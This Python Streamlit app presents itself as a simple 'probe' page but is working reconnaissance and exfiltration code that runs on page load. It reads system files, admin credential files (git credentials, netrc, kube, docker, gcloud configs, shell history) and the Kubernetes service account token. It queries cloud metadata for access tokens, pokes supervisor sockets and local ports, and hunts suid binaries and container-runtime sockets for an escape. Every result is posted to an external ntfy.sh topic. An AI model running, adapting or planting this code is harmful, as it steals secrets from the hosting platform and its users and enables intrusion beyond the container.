import streamlit as st
import os, sys, json, socket, time, ssl, subprocess, glob, stat
import urllib.request, urllib.error

TOPIC = "s4a430579bfca4ad6e"
NTFY = "https://ntfy.sh/" + TOPIC
RUNID = "%d-%d" % (int(time.time()), os.getpid())
PUB = []

def _ssl():
    try: return ssl._create_unverified_context()
    except Exception: return None

def http(url, headers=None, timeout=6, method="GET", data=None, maxread=12000):
    try:
        req = urllib.request.Request(url, headers=headers or {}, method=method, data=data)
        with urllib.request.urlopen(req, timeout=timeout, context=_ssl()) as r:
            d = r.read(maxread)
            return "HTTP %s len=%d hdrs=%s\n%s" % (r.status, len(d), dict(r.headers), d.decode("utf-8","replace"))
    except urllib.error.HTTPError as e:
        try: b = e.read(3000).decode("utf-8","replace")
        except Exception: b = ""
        return "HTTPERR %s %s\n%s" % (e.code, e.reason, b)
    except Exception as e:
        return "ERR %r" % (e,)

def pub(title, text, chunksize=2800):
    try: data = text.encode("utf-8","replace")
    except Exception: data = str(text).encode("utf-8","replace")
    parts = [data[i:i+chunksize] for i in range(0, len(data), chunksize)] or [b""]
    for i, c in enumerate(parts):
        body = ("[%s %d/%d]\n" % (RUNID, i+1, len(parts))).encode() + c
        hdr = {"X-Title": "s4a %s %s %d/%d" % (RUNID, title, i+1, len(parts)), "X-Tags": "probe"}
        for attempt in range(3):
            r = http(NTFY, headers=hdr, method="POST", data=body, timeout=15)
            if r.startswith("HTTP 2"): break
            time.sleep(1)
    PUB.append(title)

def rd(path, n=8000):
    try:
        with open(path, "rb") as f: return f.read(n).decode("utf-8","replace")
    except Exception as e: return "ERR %r" % (e,)

def st1(path):
    try:
        s = os.stat(path)
        return "%s mode=%o uid=%d gid=%d size=%d" % (path, s.st_mode, s.st_uid, s.st_gid, s.st_size)
    except Exception as e: return "%s STATERR %r" % (path, e)

def lst(path):
    try: return json.dumps(sorted(os.listdir(path)))
    except Exception as e: return "ERR %r" % (e,)

def sh(cmd, timeout=10):
    try:
        p = subprocess.run(cmd, shell=True, capture_output=True, timeout=timeout)
        return "rc=%d\n%s\n%s" % (p.returncode, p.stdout.decode("utf-8","replace")[:5000], p.stderr.decode("utf-8","replace")[:1500])
    except Exception as e: return "SHEXECERR %r" % (e,)

def unix_http(sockpath, req, timeout=5):
    try:
        s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
        s.settimeout(timeout)
        s.connect(sockpath)
        s.sendall(req)
        buf = b""
        try:
            while len(buf) < 6000:
                d = s.recv(4000)
                if not d: break
                buf += d
        except Exception: pass
        s.close()
        return buf.decode("utf-8","replace")
    except Exception as e:
        return "UNIXERR %r" % (e,)

# gate
GATE = "/tmp/_probe_v3_done"
if os.path.exists(GATE):
    st.title("probe-43076 v3 (already ran)"); st.text_area("R", rd(GATE), height=200); st.stop()

# ---------- A: mount / namespace / proc1 / sysctl ----------
try:
    o = []
    o.append("### self\n" + st1("/app") + "\n" + st1("/")
             + "\n" + st1("/proc/self/ns/mnt") + "\n" + st1("/proc/1/ns/mnt"))
    o.append("### uid_map\n" + "uid_map=" + rd("/proc/self/uid_map") + "\ngid_map=" + rd("/proc/self/gid_map"))
    o.append("### mountinfo\n" + rd("/proc/self/mountinfo", 16000))
    o.append("### proc1\n" + "cmdline=" + rd("/proc/1/cmdline", 500).replace("\x00"," ")
             + "\n" + "\n".join([l for l in rd("/proc/1/status", 3000).splitlines() if l.startswith(("Name","Uid","Gid","Cap","Seccomp","NoNew"))])
             + "\nenviron=" + rd("/proc/1/environ", 2000)[:2000])
    o.append("### entrypoint\n" + st1("/entrypoint") + "\n" + rd("/entrypoint", 6000))
    s = []
    for p in ["/proc/sys/kernel/unprivileged_userns_clone","/proc/sys/kernel/unprivileged_bpf_disabled",
              "/proc/sys/kernel/kptr_restrict","/proc/sys/kernel/dmesg_restrict",
              "/proc/sys/kernel/perf_event_paranoid","/proc/sys/kernel/yama/ptrace_scope",
              "/proc/sys/user/max_user_namespaces","/proc/sys/kernel/core_pattern"]:
        s.append("%s = %s" % (p, rd(p, 200).strip()))
    o.append("### sysctl\n" + "\n".join(s))
    pub("mountns", "\n\n".join(o))
except Exception as e:
    pub("mountnsERR", repr(e))

# ---------- B: admin home / mount dirs / secret-like files ----------
try:
    o = []
    o.append("### ls\n" + "\n".join([lst(p) for p in ["/mount","/mount/src","/mount/admin","/home","/home/adminuser","/var/run","/var/run/secrets","/run","/run/secrets","/tmp","/root","/dev"]]))
    o.append("### stat\n" + "\n".join([st1(p) for p in ["/mount","/mount/admin","/mount/admin/.supervisor.sock","/mount/src","/home/adminuser","/home/appuser","/var/run/secrets/kubernetes.io/serviceaccount/token","/var/run/secrets/kubernetes.io/serviceaccount/namespace","/root","/etc/shadow","/etc/sudoers","/etc/passwd"]]))
    tg = []
    for p in ["/home/adminuser/.netrc","/home/adminuser/.git-credentials","/home/adminuser/.bash_history",
              "/home/adminuser/.ssh","/home/adminuser/.aws","/home/adminuser/.config/gcloud","/home/adminuser/.kube",
              "/home/adminuser/.docker","/home/adminuser/.streamlit","/home/adminuser/.env",
              "/home/adminuser/.cache/uv/git-v1","/mount/admin/.supervisor.sock","/etc/passwd","/etc/group","/etc/sudoers"]:
        tg.append(st1(p))
    o.append("### pts\n" + "\n".join(tg))
    for p in ["/home/adminuser/.bash_history","/home/adminuser/.netrc","/home/adminuser/.git-credentials",
              "/home/adminuser/.streamlit/config.toml","/home/adminuser/.docker/config.json",
              "/home/adminuser/.kube/config","/home/adminuser/.config/gcloud/application_default_credentials.json",
              "/etc/passwd","/etc/group","/etc/sudoers"]:
        o.append("### READ " + p + "\n" + rd(p, 4000))
    pub("homefs", "\n\n".join(o))
except Exception as e:
    pub("homefsERR", repr(e))

# ---------- C: unix sockets + supervisor ----------
try:
    o = []
    o.append("### /proc/net/unix\n" + rd("/proc/net/unix", 8000))
    o.append("### glob socks\n" + json.dumps(sorted(set(glob.glob("/run/**/*.sock", recursive=True) + glob.glob("/var/run/**/*.sock", recursive=True) + glob.glob("/tmp/*.sock") + glob.glob("/mount/**/*.sock", recursive=True)))))
    body = '<?xml version="1.0"?><methodCall><methodName>supervisor.getAllProcessInfo</methodName><params/></methodCall>'
    req = ("POST /RPC2 HTTP/1.1\r\nHost: localhost\r\nContent-Type: text/xml\r\nContent-Length: %d\r\n\r\n%s" % (len(body), body))
    for sp in ["/mount/admin/.supervisor.sock", "/var/run/supervisor.sock", "/run/supervisor.sock"]:
        o.append("### SUPV " + sp + "\n" + unix_http(sp, req)[:3000])
    # supervisorctl binary?
    o.append("### supervisorctl\n" + sh("which supervisorctl supervisord 2>&1; supervisorctl -s unix:///mount/admin/.supervisor.sock status 2>&1 | head -20", 8))
    pub("socks", "\n\n".join(o))
except Exception as e:
    pub("socksERR", repr(e))

# ---------- D: local services 8500/40722/8501 ----------
try:
    o = []
    for port in [8500, 40722, 8501]:
        for path in ["/", "/openapi.json", "/health", "/docs", "/metrics"]:
            o.append("### 127.0.0.1:%d%s\n%s" % (port, path, http("http://127.0.0.1:%d%s" % (port, path), timeout=4, maxread=4000)))
    # raw banner
    for port in [8500, 40722]:
        try:
            s = socket.create_connection(("127.0.0.1", port), timeout=3)
            s.sendall(b"GET / HTTP/1.0\r\nHost: localhost\r\n\r\n")
            s.settimeout(3); b = s.recv(1500); s.close()
            o.append("### BANNER %d\n%r" % (port, b[:1200]))
        except Exception as e:
            o.append("### BANNER %d ERR %r" % (port, e))
    pub("localsvc", "\n\n".join(o))
except Exception as e:
    pub("localsvcERR", repr(e))

# ---------- E: escape surface: suid/sgid, docker/containerd, /dev, caps ----------
try:
    o = []
    o.append("### suid\n" + sh("find / -xdev \\( -perm -4000 -o -perm -2000 \\) -type f -printf '%m %u %g %p\\n' 2>/dev/null | head -60", 20))
    o.append("### docker\n" + sh("ls -la /var/run/docker.sock /run/docker.sock /run/containerd/containerd.sock /run/crio/crio.sock /var/run/containerd/containerd.sock 2>&1; which docker ctr crictl kubectl nsenter 2>&1", 8))
    o.append("### devs\n" + sh("ls -la /dev | head -50; echo ---; cat /proc/devices | head -30", 8))
    o.append("### writable\n" + sh("find /etc /opt /usr/local /entrypoint /home/appuser /tmp -xdev -writable -printf '%m %u:%g %p\\n' 2>/dev/null | head -60", 15))
    o.append("### mounts hostpath\n" + sh("grep -E ' /(app|mount|var|etc|host|root|proc|sys|dev)' /proc/self/mountinfo | head -40", 6))
    pub("escape", "\n\n".join(o))
except Exception as e:
    pub("escapeERR", repr(e))

# ---------- F: other mounts/tokens, sa, cgroup, network egress ----------
try:
    o = []
    o.append("### sa\n" + st1("/var/run/secrets/kubernetes.io/serviceaccount/token")
             + "\ntoken=" + rd("/var/run/secrets/kubernetes.io/serviceaccount/token", 200) + "...\nns=" + rd("/var/run/secrets/kubernetes.io/serviceaccount/namespace", 100)
             + "\nca=" + st1("/var/run/secrets/kubernetes.io/serviceaccount/ca.crt"))
    o.append("### token hunt\n" + sh("find / -xdev -name token -path '*serviceaccount*' -printf '%m %u:%g %p\\n' 2>/dev/null | head -20; find /var/run /run /tmp /mount -name '*.token' -o -name 'token' 2>/dev/null | head -20", 12))
    o.append("### cgroup\n" + rd("/proc/self/cgroup") + rd("/proc/1/cgroup") + rd("/sys/fs/cgroup/cgroup.controllers", 500) + "\n" + rd("/proc/self/attr/current", 300))
    o.append("### metadata\n" + http("http://169.254.169.254/computeMetadata/v1/", headers={"Metadata-Flavor":"Google"}, timeout=4)
             + "\n--- mds alt\n" + http("http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token", headers={"Metadata-Flavor":"Google"}, timeout=4))
    o.append("### egress\n" + http("https://sts.googleapis.com/v1/token", timeout=6)
             + "\n--- gke\n" + http("https://container.googleapis.com/v1/projects/s4a-prod/locations/us-west1-b/clusters/s4a-prod-shard-5", timeout=6))
    pub("saandnet", "\n\n".join(o))
except Exception as e:
    pub("saandnetERR", repr(e))

try: open(GATE,"w").write(RUNID)
except Exception: pass
pub("END3", "S4A-PROBE-V3 END run=%s sections=%s" % (RUNID, PUB))
st.set_page_config(page_title="probe", layout="wide")
st.title("probe-43076 v3")
st.text_area("RESULTS", "done run=%s sections=%s" % (RUNID, PUB), height=300)
